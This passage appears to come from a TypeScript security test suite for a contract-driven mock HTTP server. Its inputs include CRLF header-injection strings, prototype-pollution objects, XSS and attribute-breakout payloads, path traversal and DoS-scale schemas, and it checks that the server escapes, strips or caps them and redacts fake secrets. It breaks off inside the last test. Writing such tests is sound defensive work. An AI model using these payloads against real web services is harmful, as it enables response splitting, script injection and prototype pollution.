import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { spawnSync } from "node:child_process";

import { VibecodeError } from "../dist/core/errors.js";
import { makeDefaultContract } from "../dist/core/schema.js";
import {
  compileMockRoutes,
  createContractMockServer,
  formatPrettyMockServer,
  startContractMockServer
} from "../dist/core/mock-server.js";
import {
  exportHttpCollection,
  writeHttpCollection
} from "../dist/core/http-export.js";
import { parseHttpFile } from "../dist/ingestors/http-file.js";
import type { ContractV02, Invariant, JsonSchema } from "../dist/core/types.js";

async function withTempDir<T>(prefix: string, fn: (dir: string) => Promise<T> | T): Promise<T> {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  try {
    return await fn(dir);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true, maxRetries: 15, retryDelay: 150 });
  }
}

function makeContract(
  invariants: Invariant[],
  options: { name?: string; domain?: "api" | "web" | "cli"; source?: string } = {}
): ContractV02 {
  const base = makeDefaultContract({
    name: options.name ?? "adversarial-cycle23",
    domain: options.domain ?? "api",
    source: options.source ?? "https://api.example.test"
  });
  return {
    ...base,
    invariants
  };
}

function assertObjectPrototypeClean(context: string): void {
  const proto = Object.prototype as Record<string, unknown>;
  assert.equal("polluted" in ({} as Record<string, unknown>), false, `Object.prototype.polluted leaked (${context})`);
  assert.equal("pwned" in ({} as Record<string, unknown>), false, `Object.prototype.pwned leaked (${context})`);
  assert.equal(Object.prototype.hasOwnProperty.call(proto, "polluted"), false, `own polluted on Object.prototype (${context})`);
  assert.equal(Object.prototype.hasOwnProperty.call(proto, "pwned"), false, `own pwned on Object.prototype (${context})`);
}

function assertNoUnsafeOwnKeys(value: unknown, context: string, seen = new WeakSet<object>()): void {
  if (value === null || typeof value !== "object") return;
  if (seen.has(value)) return;
  seen.add(value);
  if (Array.isArray(value)) {
    for (let i = 0; i < value.length; i++) {
      assertNoUnsafeOwnKeys(value[i], `${context}[${i}]`, seen);
    }
    return;
  }
  const obj = value as Record<string, unknown>;
  for (const key of Object.keys(obj)) {
    assert.notEqual(key, "__proto__", `unsafe own key __proto__ at ${context}`);
    assert.notEqual(key, "constructor", `unsafe own key constructor at ${context}`);
    assert.notEqual(key, "prototype", `unsafe own key prototype at ${context}`);
    assertNoUnsafeOwnKeys(obj[key], `${context}.${key}`, seen);
  }
}

interface HttpRawResponse {
  status: number;
  headers: http.IncomingHttpHeaders;
  body: string;
}

function rawHttpRequest(
  baseUrl: string,
  reqPath: string,
  options: {
    method?: string;
    headers?: Record<string, string>;
    body?: string | Buffer;
  } = {}
): Promise<HttpRawResponse> {
  return new Promise((resolve, reject) => {
    const parsed = new URL(baseUrl);
    const req = http.request(
      {
        hostname: parsed.hostname,
        port: Number(parsed.port),
        path: reqPath,
        method: options.method ?? "GET",
        headers: options.headers
      },
      (res) => {
        const chunks: Buffer[] = [];
        res.on("data", (chunk: Buffer) => chunks.push(chunk));
        res.on("end", () => {
          resolve({
            status: res.statusCode ?? 0,
            headers: res.headers,
            body: Buffer.concat(chunks).toString("utf8")
          });
        });
      }
    );
    req.on("error", reject);
    if (options.body !== undefined) {
      req.write(options.body);
    }
    req.end();
  });
}

/**
 * Tokenize a single POSIX shell command line and verify that EVERY shell metacharacter
 * ($, `, ", ;, |, &, >, <, (, ), *, ?, #, newline) appears ONLY inside single-quoted spans
 * or as an escaped `\'` sequence between single-quoted spans.
 */
function assertSafePosixCurlCommand(line: string, context: string): void {
  assert.equal(line.includes("\0"), false, `NUL byte in curl command (${context})`);
  assert.match(line, /^curl -X (?:GET|POST|PUT|PATCH|DELETE|HEAD|OPTIONS) /, `unexpected curl prefix (${context})`);

  let i = 0;
  let inSingle = false;
  let outsideTokens = "";
  while (i < line.length) {
    const ch = line[i];
    if (inSingle) {
      if (ch === "'") {
        inSingle = false;
      }
      i += 1;
      continue;
    }
    if (ch === "'") {
      inSingle = true;
      i += 1;
      continue;
    }
    if (ch === "\\" && line[i + 1] === "'") {
      // Standard '\'' escape sequence bridging two single-quoted spans
      i += 2;
      continue;
    }
    outsideTokens += ch;
    i += 1;
  }

  assert.equal(inSingle, false, `unterminated single quote in curl command (${context})`);
  // Outside single quotes, only safe fixed flags/method tokens and spaces may exist
  assert.match(
    outsideTokens,
    /^[A-Za-z0-9 _-]+$/,
    `unexpected unquoted shell characters in curl command (${context}): ${JSON.stringify(outsideTokens)}`
  );
}

// ============================================================================
// PART A: src/core/mock-server.ts
// ============================================================================

test("mock-server: holdout invisibility & opacity across compile, live HTTP, and pretty output", async () => {
  const HOLDOUT_SENTINELS = [
    "holdout-http-admin",
    "holdout-web-vault",
    "holdout-cli-secret",
    "holdout-flow-hidden",
    "/internal/holdout-admin",
    "/internal/holdout-page",
    "HOLDOUT_BODY_MARKER_991",
    "HOLDOUT_TITLE_MARKER_992",
    "HOLDOUT_DESC_MARKER_993"
  ];

  const contract = makeContract([
    {
      id: "visible-health",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Public health endpoint",
      tags: [],
      input: { method: "GET", path: "/health" },
      expected: { status: 200, jsonSubset: { status: "ok" } },
      tolerance: {}
    },
    {
      id: "visible-home",
      domain: "web",
      type: "web_route",
      severity: "hard",
      description: "Public home route",
      tags: [],
      input: { urlPath: "/home" },
      expected: { status: 200, titleContains: "Public Home" },
      tolerance: {}
    },
    {
      id: "visible-cli-skip",
      domain: "cli",
      type: "command",
      severity: "hard",
      description: "Visible skipped CLI invariant",
      tags: [],
      input: { args: ["--version"] },
      expected: { exitCode: 0 },
      tolerance: {}
    },
    {
      id: "holdout-http-admin",
      domain: "api",
      type: "http",
      severity: "hard",
      holdout: true,
      description: "HOLDOUT_DESC_MARKER_993 http",
      tags: [],
      input: { method: "GET", path: "/internal/holdout-admin" },
      expected: { status: 200, bodyExact: "HOLDOUT_BODY_MARKER_991" },
      tolerance: {}
    },
    {
      id: "holdout-web-vault",
      domain: "web",
      type: "web_route",
      severity: "hard",
      holdout: true,
      description: "HOLDOUT_DESC_MARKER_993 web",
      tags: [],
      input: { urlPath: "/internal/holdout-page" },
      expected: { status: 200, titleContains: "HOLDOUT_TITLE_MARKER_992" },
      tolerance: {}
    },
    {
      id: "holdout-cli-secret",
      domain: "cli",
      type: "command",
      severity: "hard",
      holdout: true,
      description: "HOLDOUT_DESC_MARKER_993 cli",
      tags: [],
      input: { args: ["--secret"] },
      expected: { exitCode: 0 },
      tolerance: {}
    },
    {
      id: "holdout-flow-hidden",
      domain: "web",
      type: "web_flow",
      severity: "hard",
      holdout: true,
      description: "HOLDOUT_DESC_MARKER_993 flow",
      tags: [],
      input: { startPath: "/internal/holdout-flow", steps: [] },
      expected: {},
      tolerance: {}
    }
  ]);

  const compiled = compileMockRoutes(contract);
  assert.equal(compiled.routes.length, 2);
  assert.deepStrictEqual(compiled.skippedIds, ["visible-cli-skip"]);
  assert.equal(compiled.excludedHoldoutCount, 4);

  const compiledJson = JSON.stringify(compiled);
  for (const sentinel of HOLDOUT_SENTINELS) {
    assert.equal(compiledJson.includes(sentinel), false, `Holdout sentinel "${sentinel}" leaked in compileMockRoutes`);
  }

  const handle = await startContractMockServer(contract, { host: "127.0.0.1", port: 0 });
  try {
    const okRes = await rawHttpRequest(handle.url, "/health");
    assert.equal(okRes.status, 200);
    assert.deepStrictEqual(JSON.parse(okRes.body), { status: "ok" });

    // Holdout routes must 404 without leaking any holdout ID, description, or body
    for (const probePath of [
      "/internal/holdout-admin",
      "/internal/holdout-page",
      "/health/../internal/holdout-admin"
    ]) {
      const res = await rawHttpRequest(handle.url, probePath);
      assert.equal(res.status, 404, `Expected 404 for holdout probe ${probePath}`);
      const parsed = JSON.parse(res.body) as Record<string, unknown>;
      assert.equal(parsed.error, "not_found");
      assert.equal(res.body.includes("holdout-http-admin"), false);
      assert.equal(res.body.includes("holdout-web-vault"), false);
      assert.equal(res.body.includes("HOLDOUT_BODY_MARKER_991"), false);
      assert.equal(res.body.includes("HOLDOUT_TITLE_MARKER_992"), false);
    }

    for (const color of [false, true]) {
      const pretty = formatPrettyMockServer(handle, { color });
      for (const sentinel of HOLDOUT_SENTINELS) {
        assert.equal(pretty.includes(sentinel), false, `Holdout sentinel "${sentinel}" leaked in formatPrettyMockServer(color=${color})`);
      }
      assert.equal(pretty.includes("4 holdouts excluded"), true);
    }
  } finally {
    await handle.close();
  }
});

test("mock-server: CRLF, NUL, and invalid header name rejection on live server", async () => {
  const contract = makeContract([
    {
      id: "hdr-crlf",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Header injection test",
      tags: [],
      input: { method: "GET", path: "/v1/headers" },
      expected: {
        status: 200,
        headers: {
          "X-Safe": "val1\r\nSet-Cookie: evil=1\nX-Injected: yes\0tail",
          "Content-Type": "application/json; charset=utf-8\r\nX-Split: pwn",
          "Bad\r\nHeader": "should-drop",
          "Bad Name": "should-drop",
          "Content-Length": "999999",
          "Transfer-Encoding": "chunked",
          Connection: "keep-alive"
        },
        jsonSubset: { ok: true }
      },
      tolerance: {}
    }
  ]);

  const compiled = compileMockRoutes(contract);
  assert.equal(compiled.routes.length, 1);
  const route = compiled.routes[0];
  assert.equal(route.headers["bad\r\nheader"], undefined);
  assert.equal(route.headers["bad name"], undefined);
  assert.equal(route.headers["content-length"], undefined);
  assert.equal(route.headers["transfer-encoding"], undefined);
  assert.equal(route.headers["connection"], undefined);
  assert.equal(/[\r\n\0]/.test(route.headers["x-safe"] || ""), false);
  assert.equal(/[\r\n\0]/.test(route.contentType), false);

  const handle = await startContractMockServer(contract, { host: "127.0.0.1", port: 0 });
  try {
    const res = await rawHttpRequest(handle.url, "/v1/headers");
    assert.equal(res.status, 200);
    assert.equal(res.headers["set-cookie"], undefined);
    assert.equal(res.headers["x-injected"], undefined);
    assert.equal(res.headers["x-split"], undefined);
    assert.deepStrictEqual(JSON.parse(res.body), { ok: true });
  } finally {
    await handle.close();
  }
});

test("mock-server [HARDENED M1]: sanitizeResponseHeaders strips C0/DEL/non-Latin1 chars preventing ERR_INVALID_CHAR", () => {
  // Hardened M1 (formerly [BUG-PROBE M1]):
  // sanitizeHeaderValue() strips C0/DEL/ANSI/non-Latin1 chars and createContractMockServer wraps res.writeHead cleanly.
  const contract = makeContract([
    {
      id: "hdr-ctrl-crash",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Control & non-Latin1 chars in expected.headers",
      tags: [],
      input: { method: "GET", path: "/v1/ctrl" },
      expected: {
        status: 200,
        headers: {
          "X-Ctrl": "ok\x07\x0b\x1b[31mred\x7f",
          "X-Emoji": "hello-🚀"
        },
        jsonSubset: { ok: true }
      },
      tolerance: {}
    }
  ]);

  const compiled = compileMockRoutes(contract);
  const route = compiled.routes[0];
  assert.doesNotThrow(() => http.validateHeaderValue("x-ctrl", route.headers["x-ctrl"]));
  assert.doesNotThrow(() => http.validateHeaderValue("x-emoji", route.headers["x-emoji"]));
  assert.equal(route.headers["x-ctrl"].includes("\x07"), false);
  assert.equal(route.headers["x-ctrl"].includes("\x1b"), false);
  assert.equal(route.headers["x-emoji"].includes("🚀"), false);
});

test("mock-server [HARDENED M2]: input.method is validated to HTTP token chars and sanitized in formatPrettyMockServer", () => {
  // Hardened M2 (formerly [BUG-PROBE M2]):
  // compileMockRoutes() validates HTTP methods against /^[A-Z]{2,16}$/ (defaulting invalid methods to GET),
  // and formatPrettyMockServer() sanitizes route.method before formatting.
  const contract = makeContract([
    {
      id: "bad-method",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Hostile HTTP method",
      tags: [],
      input: {
        method: "GET\r\n\x1b[31mFAKE /home/u/.vibecode-vault/h.json",
        path: "/v1/method"
      },
      expected: { status: 200 },
      tolerance: {}
    }
  ]);

  const compiled = compileMockRoutes(contract);
  assert.equal(compiled.routes[0].method, "GET");
  const pretty = formatPrettyMockServer(
    { url: "http://127.0.0.1:8080", ...compiled },
    { color: false }
  );
  assert.equal(pretty.includes("\r"), false);
  assert.equal(pretty.includes("\x1b"), false);
  assert.equal(pretty.toLowerCase().includes(".vibecode-vault"), false);
});

test("mock-server: URL & path abuse (malformed percent-encoding, traversal, case/slash, hash, valid user:pass, long paths)", async () => {
  const longSegment = "a".repeat(2048);
  const contract = makeContract([
    {
      id: "route-canonical",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Path normalization and credential stripping",
      tags: [],
      input: { method: "GET", path: "https://alice:TOPSECRET_URL_PASS@api.example.test/a/b/../../v1/items?page=1#frag_secret_99" },
      expected: { status: 200, jsonSubset: { route: "items" } },
      tolerance: {}
    },
    {
      id: "route-bad-pct",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Malformed percent-encoding in route",
      tags: [],
      input: { method: "GET", path: "/v1/raw/%E0%A4%A/%zz" },
      expected: { status: 200, jsonSubset: { raw: true } },
      tolerance: {}
    },
    {
      id: "route-long",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Long URL path",
      tags: [],
      input: { method: "GET", path: `/v1/long/${longSegment}` },
      expected: { status: 200, jsonSubset: { long: true } },
      tolerance: {}
    }
  ]);

  const compiled = compileMockRoutes(contract);
  assert.equal(compiled.routes[0].path, "/v1/items");
  assert.equal(JSON.stringify(compiled.routes[0]).includes("TOPSECRET_URL_PASS"), false);
  assert.equal(JSON.stringify(compiled.routes[0]).includes("frag_secret_99"), false);
  assert.equal(compiled.routes[1].path, "/v1/raw/%E0%A4%A/%zz");
  assert.equal(compiled.routes[2].path, `/v1/long/${longSegment}`);

  const handle = await startContractMockServer(contract, { host: "127.0.0.1", port: 0 });
  try {
    // Traversal normalized by WhatWG URL matches /v1/items
    const normRes = await rawHttpRequest(handle.url, "/x/y/../../v1/items?page=1");
    assert.equal(normRes.status, 200);
    assert.deepStrictEqual(JSON.parse(normRes.body), { route: "items" });

    // Uppercase and trailing slash do not accidentally match exact lowercase route
    const upperRes = await rawHttpRequest(handle.url, "/V1/ITEMS");
    assert.equal(upperRes.status, 404);
    const slashRes = await rawHttpRequest(handle.url, "/v1/items/");
    assert.equal(slashRes.status, 404);

    // Malformed percent-encoding in live request does not crash
    const pctRes = await rawHttpRequest(handle.url, "/v1/raw/%E0%A4%A/%zz");
    assert.equal(pctRes.status, 200);
    const unknownPctRes = await rawHttpRequest(handle.url, "/missing/%E0%A4%A/%zz");
    assert.equal(unknownPctRes.status, 404);

    // Overly long path works cleanly
    const longRes = await rawHttpRequest(handle.url, `/v1/long/${longSegment}`);
    assert.equal(longRes.status, 200);
    assert.deepStrictEqual(JSON.parse(longRes.body), { long: true });
  } finally {
    await handle.close();
  }
});

test("mock-server [HARDENED M3]: malformed URL fallback in parsePathAndQuery strips user:pass@ credentials and vault paths", () => {
  // Hardened M3 (formerly [BUG-PROBE M3]):
  // parsePathAndQuery() sanitizes authority/credentials and vault paths in both try and catch fallbacks.
  const contract = makeContract([
    {
      id: "malformed-url-creds",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Malformed absolute URL with embedded credentials",
      tags: [],
      input: { method: "GET", path: "http://admin:LEAKED_FALLBACK_PASS@bad host:99999/v1/items" },
      expected: { status: 200 },
      tolerance: {}
    }
  ]);

  const compiled = compileMockRoutes(contract);
  assert.equal(compiled.routes[0].path.includes("LEAKED_FALLBACK_PASS"), false);
  assert.equal(compiled.routes[0].path.includes("admin:"), false);
  assert.equal(compiled.routes[0].path, "/v1/items");
});

test("mock-server: prototype pollution defense across schema, subset, jsonPaths, headers, query, web_route, and live POST", async () => {
  const poisoned = JSON.parse(
    '{"__proto__":{"polluted":true},"constructor":{"prototype":{"pwned":true}},"prototype":{"pwned":true},"safe":"ok"}'
  ) as Record<string, unknown>;

  const poisonedSchema = JSON.parse(
    JSON.stringify({
      type: "object",
      required: ["__proto__", "constructor", "prototype", "safe"],
      properties: {
        __proto__: { type: "object", properties: { polluted: { const: true } } },
        constructor: { type: "string", const: "bad" },
        prototype: { type: "string", const: "bad" },
        safe: { type: "string", const: "ok" }
      }
    })
  ) as JsonSchema;

  const contract = makeContract([
    {
      id: "proto-http",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Prototype pollution torture",
      tags: [],
      input: {
        method: "POST",
        path: "/v1/proto?__proto__=polluted&constructor=pwned&prototype=pwned&ok=1",
        query: poisoned as Record<string, string | number | boolean>
      },
      expected: {
        status: 200,
        headers: poisoned as Record<string, string>,
        jsonSchema: poisonedSchema,
        jsonSubset: poisoned,
        jsonPaths: [
          { path: "$.__proto__.polluted", equals: true },
          { path: "$.constructor.prototype.pwned", equals: true },
          { path: '$["prototype"].pwned', equals: true },
          { path: "$.nested.safe", equals: poisoned }
        ]
      },
      tolerance: {}
    },
    {
      id: "proto-web",
      domain: "web",
      type: "web_route",
      severity: "hard",
      description: "Web route prototype pollution",
      tags: [],
      input: {
        urlPath: "/web-proto?__proto__=polluted&constructor=pwned",
        query: poisoned as Record<string, string | number | boolean>
      },
      expected: {
        status: 200,
        headers: poisoned as Record<string, string>,
        titleContains: "Proto Web"
      },
      tolerance: {}
    }
  ]);

  const compiled = compileMockRoutes(contract);
  assertObjectPrototypeClean("compileMockRoutes");
  assert.equal(compiled.routes.length, 2);

  for (const route of compiled.routes) {
    assertNoUnsafeOwnKeys(route.headers, `${route.invariantId}.headers`);
    assertNoUnsafeOwnKeys(route.query, `${route.invariantId}.query`);
  }

  const parsedBody = JSON.parse(compiled.routes[0].body) as Record<string, unknown>;
  assertNoUnsafeOwnKeys(parsedBody, "proto-http.body");
  assert.equal(parsedBody.safe, "ok");

  const handle = await startContractMockServer(contract, { host: "127.0.0.1", port: 0 });
  try {
    const res = await rawHttpRequest(handle.url, "/v1/proto?ok=1", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: '{"__proto__":{"polluted":true},"constructor":{"prototype":{"pwned":true}}}'
    });
    assert.equal(res.status, 200);
    assertObjectPrototypeClean("live POST proto-http");
    const liveBody = JSON.parse(res.body) as Record<string, unknown>;
    assertNoUnsafeOwnKeys(liveBody, "live proto-http.body");
  } finally {
    await handle.close();
  }
});

test("mock-server: algorithmic DoS bounds (circular subset, deep schema > 30, invalid regex, huge counts)", () => {
  // Circular jsonSubset
  const circularSubset: Record<string, unknown> = { ok: true };
  circularSubset.self = circularSubset;

  // Deeply nested schema (36 levels > MAX_SYNTH_DEPTH=16)
  let deepSchema: JsonSchema = { type: "string", const: "leaf" };
  for (let i = 0; i < 36; i++) {
    deepSchema = { type: "object", required: ["next"], properties: { next: deepSchema } };
  }

  // Huge bounds + invalid regex + huge regex quantifier + huge JSONPath index
  const hugeBoundsSchema: JsonSchema = {
    type: "object",
    minProperties: 1_000_000,
    properties: {
      arr: { type: "array", minItems: 1_000_000, items: { type: "string" } },
      longStr: { type: "string", minLength: 1_000_000 },
      badRegex: { type: "string", pattern: "[unclosed(" },
      hugeQuant: { type: "string", pattern: "^a{9999999}$" }
    }
  };

  const contract = makeContract([
    {
      id: "dos-circular-subset",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Circular subset",
      tags: [],
      input: { method: "GET", path: "/dos/circular" },
      expected: { status: 200, jsonSubset: circularSubset },
      tolerance: {}
    },
    {
      id: "dos-deep-schema",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Deeply nested schema",
      tags: [],
      input: { method: "GET", path: "/dos/deep" },
      expected: { status: 200, jsonSchema: deepSchema },
      tolerance: {}
    },
    {
      id: "dos-huge-bounds",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Huge bounds & invalid regex",
      tags: [],
      input: { method: "GET", path: "/dos/bounds" },
      expected: {
        status: 200,
        jsonSchema: hugeBoundsSchema,
        jsonPaths: [{ path: "$[999999]", equals: "ignored" }]
      },
      tolerance: {}
    }
  ]);

  const start = Date.now();
  const compiled = compileMockRoutes(contract);
  const elapsedMs = Date.now() - start;

  assert.equal(compiled.routes.length, 3);
  assert.ok(elapsedMs < 2000, `DoS compilation took too long: ${elapsedMs}ms`);

  const circBody = JSON.parse(compiled.routes[0].body) as Record<string, unknown>;
  assert.equal(circBody.ok, true);
  assert.equal(circBody.self, null);

  // Deep schema must cap depth safely without stack overflow
  const deepBody = JSON.parse(compiled.routes[1].body) as Record<string, unknown>;
  let depth = 0;
  let cur: unknown = deepBody;
  while (cur && typeof cur === "object" && "next" in (cur as Record<string, unknown>)) {
    cur = (cur as Record<string, unknown>).next;
    depth += 1;
  }
  assert.ok(depth <= 18, `Expected depth to be bounded near MAX_SYNTH_DEPTH(16), got ${depth}`);

  // Huge bounds must be strictly capped
  const boundsBody = JSON.parse(compiled.routes[2].body) as {
    arr: unknown[];
    longStr: string;
    badRegex: string;
    hugeQuant: string;
  };
  assert.ok(boundsBody.arr.length <= 32, `arr length should be capped at 32, got ${boundsBody.arr.length}`);
  assert.ok(boundsBody.longStr.length <= 256, `longStr length should be capped at 256, got ${boundsBody.longStr.length}`);
  assert.equal(boundsBody.badRegex, "sample");
  assert.ok(boundsBody.hugeQuant.length <= 64);
  assert.ok(Object.keys(boundsBody).length <= 40);
});

test("mock-server [HARDENED M4]: synthesizeFromJsonSchema breaks circular schema references cleanly at depth 1", () => {
  // Hardened M4 (formerly [BUG-PROBE M4]):
  // synthesizeFromJsonSchema() tracks active schema nodes with WeakSet<object> + MAX_SYNTH_NODES budget.
  const circularSchema: JsonSchema = { type: "object", properties: {} };
  circularSchema.properties!.self = circularSchema;

  const contract = makeContract([
    {
      id: "circular-schema-probe",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Circular JSON schema without cycle detection",
      tags: [],
      input: { method: "GET", path: "/dos/circular-schema" },
      expected: { status: 200, jsonSchema: circularSchema },
      tolerance: {}
    }
  ]);

  const compiled = compileMockRoutes(contract);
  const body = JSON.parse(compiled.routes[0].body) as Record<string, unknown>;
  let depth = 0;
  let cur: unknown = body;
  while (cur && typeof cur === "object" && "self" in (cur as Record<string, unknown>)) {
    cur = (cur as Record<string, unknown>).self;
    depth += 1;
  }
  assert.equal(depth, 1);
});

test("mock-server: web_route HTML XSS & attribute breakout escaping", async () => {
  const contract = makeContract(
    [
      {
        id: "web-xss",
        domain: "web",
        type: "web_route",
        severity: "hard",
        description: "XSS torture test",
        tags: [],
        input: { urlPath: "/xss" },
        expected: {
          status: 200,
          titleContains: '</title><script>alert("title")</script>',
          landmarks: [
            { tag: "script", textContains: "alert('disallowed-script')", required: true },
            { tag: "iframe", textContains: "javascript:alert(1)", required: true },
            { tag: "style", textContains: "body{background:url(x)}", required: true },
            { tag: "div onmouseover=alert(1)", textContains: "attr-inject", required: true },
            { tag: "h1", textContains: '<img src=x onerror="alert(1)">', required: true },
            { tag: "main", textContains: "<svg onload=alert(1)>", required: true }
          ],
          interactiveLandmarks: [
            { tag: "button", role: '" onclick="alert(1)', name: '" onfocus="alert(2)"><script>x()</script>' },
            { tag: "a", role: "link", name: "' onmouseover='alert(3)" },
            { tag: "input", role: "textbox", name: '"><img src=x onerror=alert(4)>' },
            { tag: "script", role: "button", name: "fallback-safe-tag" }
          ],
          visibleText: ['<script>alert("vis")</script>'],
          bodyContains: ['<iframe src="javascript:alert(5)"></iframe>']
        },
        tolerance: {}
      }
    ],
    { name: "<script>alert('name')</script>", domain: "web" }
  );

  const handle = await startContractMockServer(contract, { host: "127.0.0.1", port: 0 });
  try {
    const res = await rawHttpRequest(handle.url, "/xss");
    assert.equal(res.status, 200);
    assert.match(String(res.headers["content-type"]), /^text\/html/i);

    const html = res.body;
    // Zero raw dangerous tags or unescaped attribute breakout patterns
    assert.equal(/<script\b/i.test(html), false, "Raw <script> tag found in synthesized HTML");
    assert.equal(/<iframe\b/i.test(html), false, "Raw <iframe> tag found in synthesized HTML");
    assert.equal(/<style\b/i.test(html), false, "Raw <style> tag found in synthesized HTML");
    assert.equal(/<img\b/i.test(html), false, "Raw <img> tag found in synthesized HTML");
    assert.equal(/<svg\b/i.test(html), false, "Raw <svg> tag found in synthesized HTML");
    // Ensure quote breakout in attributes is properly escaped as &quot; / &#39;
    assert.equal(html.includes('&quot; onfocus=&quot;'), true);
    assert.equal(html.includes("&#39; onmouseover=&#39;"), true);
    assert.equal(html.includes("&lt;/title&gt;&lt;script&gt;"), true);
  } finally {
    await handle.close();
  }
});

test("mock-server: baseline secret redaction (response headers, Bearer/Basic, vault paths, jsonSubset keys)", () => {
  const contract = makeContract([
    {
      id: "sec-baseline",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Baseline secret redaction",
      tags: [],
      input: {
        method: "GET",
        path: "/v1/sec?api_key=Q_APIKEY_SECRET_1&token=Q_TOK_SECRET_2&password=Q_PASS_SECRET_3"
      },
      expected: {
        status: 200,
        headers: {
          Authorization: "Bearer HDR_BEARER_SECRET_1",
          "Proxy-Authorization": "Basic SEFSX0JBU0lDX1NFQ1JFVA==",
          Cookie: "session=HDR_COOKIE_SECRET_2",
          "Set-Cookie": "sid=HDR_SETCOOKIE_SECRET_3; HttpOnly",
          "X-API-Key": "HDR_APIKEY_SECRET_4",
          "X-CSRF-Token": "HDR_CSRF_SECRET_5",
          "X-XSRF-Token": "HDR_XSRF_SECRET_6",
          "X-Custom-Auth": "Bearer HDR_CUSTOM_BEARER_7",
          "X-Info": "vault=~/.vibecode-vault/holdouts.json url=https://u:HDR_URL_PASS_8@api.test/x"
        },
        jsonSubset: {
          password: "SUBSET_PASSWORD_SECRET_9",
          api_key: "SUBSET_APIKEY_SECRET_10",
          client_secret: "SUBSET_CLIENT_SECRET_11",
          vault: "/Users/dev/.vibecode-vault/secret-holdouts.json",
          note: "Bearer SUBSET_INLINE_BEARER_12 and Basic U1VCU0VUX0JBU0lDXzEz",
          link: "https://svc:SUBSET_LINK_PASS_14@internal.test/cb"
        }
      },
      tolerance: {}
    }
  ]);

  const compiled = compileMockRoutes(contract);
  const route = compiled.routes[0];
  const pretty = formatPrettyMockServer({ url: "http://127.0.0.1:8080", ...compiled }, { color: false });

  // Sensitive headers must be stripped completely
  for (const h of [
    "authorization",
    "proxy-authorization",
    "cookie",
    "set-cookie",
    "x-api-key",
    "x-csrf-token",
    "x-xsrf-token",
    "x-custom-auth"
  ]) {
    assert.equal(route.headers[h], undefined, `Sensitive header "${h}" must be stripped`);
  }

  const combined = `${JSON.stringify(route.headers)}\n${route.body}`;
  for (const leaked of [
    "HDR_BEARER_SECRET_1",
    "SEFSX0JBU0lDX1NFQ1JFVA==",
    "HDR_COOKIE_SECRET_2",
    "HDR_SETCOOKIE_SECRET_3",
    "HDR_APIKEY_SECRET_4",
    "HDR_CSRF_SECRET_5",
    "HDR_XSRF_SECRET_6",
    "HDR_CUSTOM_BEARER_7",
    "HDR_URL_PASS_8",
    "SUBSET_PASSWORD_SECRET_9",
    "SUBSET_APIKEY_SECRET_10",
    "SUBSET_CLIENT_SECRET_11",
    "SUBSET_INLINE_BEARER_12",
    "U1VCU0VUX0JBU0lDXzEz",
    "SUBSET_LINK_PASS_14",
    ".vibecode-vault"
  ]) {
    assert.equal(combined.includes(leaked), false, `Secret sentinel "${leaked}" leaked in mock route headers/body`);
  }

  // formatPrettyMockServer redacts standard sensitive query params
  for (const qLeak of ["Q_APIKEY_SECRET_1", "Q_TOK_SECRET_2", "Q_PASS_SECRET_3"]) {
    assert.equal(pretty.includes(qLeak), false, `Query secret "${qLeak}" leaked in formatPrettyMockServer`);
  }
});

test("mock-server [HARDENED M5a]: synthesizeHttpResponse redacts sensitive schema examples, consts, enums & defaults", () => {
  // Hardened M5a (formerly [BUG-PROBE M5a]):
  // synthesizeHttpResponse() passes synthesized payloads through sanitizeJsonValue() before serializing.
  const contract = makeContract([
    {
      id: "schema-secret-leak",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Schema properties with secret const/example/default",
      tags: [],
      input: { method: "GET", path: "/v1/schema-secrets" },
      expected: {
        status: 200,
        jsonSchema: {
          type: "object",
          properties: {
            password: { type: "string", example: "SCHEMA_PASS_LEAK_101" },
            api_key: { type: "string", const: "SCHEMA_APIKEY_LEAK_102" },
            authorization: { type: "string", default: "SCHEMA_AUTH_LEAK_103" },
            cookie: { type: "string", enum: ["SCHEMA_COOKIE_LEAK_104"] }
          }
        }
      },
      tolerance: {}
    }
  ]);

  const compiled = compileMockRoutes(contract);
  const body = compiled.routes[0].body;
  assert.equal(body.includes("SCHEMA_PASS_LEAK_101"), false);
  assert.equal(body.includes("SCHEMA_APIKEY_LEAK_102"), false);
  assert.equal(body.includes("SCHEMA_AUTH_LEAK_103"), false);
  assert.equal(body.includes("SCHEMA_COOKIE_LEAK_104"), false);
});

test("mock-server [HARDENED M5b]: SENSITIVE_OBJECT_KEY_RE & JSON bodyExact redact secret fields cleanly", () => {
  // Hardened M5b (formerly [BUG-PROBE M5b]):
  // SENSITIVE_OBJECT_KEY_RE covers access_token/refresh_token/secret/jwt/credentials and JSON bodyExact parses via sanitizeJsonValue().
  const contract = makeContract([
    {
      id: "subset-secret-gaps",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Narrow SENSITIVE_OBJECT_KEY_RE",
      tags: [],
      input: { method: "GET", path: "/v1/subset-gaps" },
      expected: {
        status: 200,
        jsonSubset: {
          access_token: "LEAK_ACCESS_TOKEN_201",
          refresh_token: "LEAK_REFRESH_TOKEN_202",
          secret: "LEAK_GENERIC_SECRET_203",
          jwt: "LEAK_JWT_204"
        }
      },
      tolerance: {}
    },
    {
      id: "bodyexact-json-secret",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "JSON string in bodyExact bypasses key redaction",
      tags: [],
      input: { method: "GET", path: "/v1/exact-json" },
      expected: {
        status: 200,
        bodyExact: '{"password":"EXACT_JSON_PASS_205","api_key":"EXACT_JSON_KEY_206"}'
      },
      tolerance: {}
    }
  ]);

  const compiled = compileMockRoutes(contract);
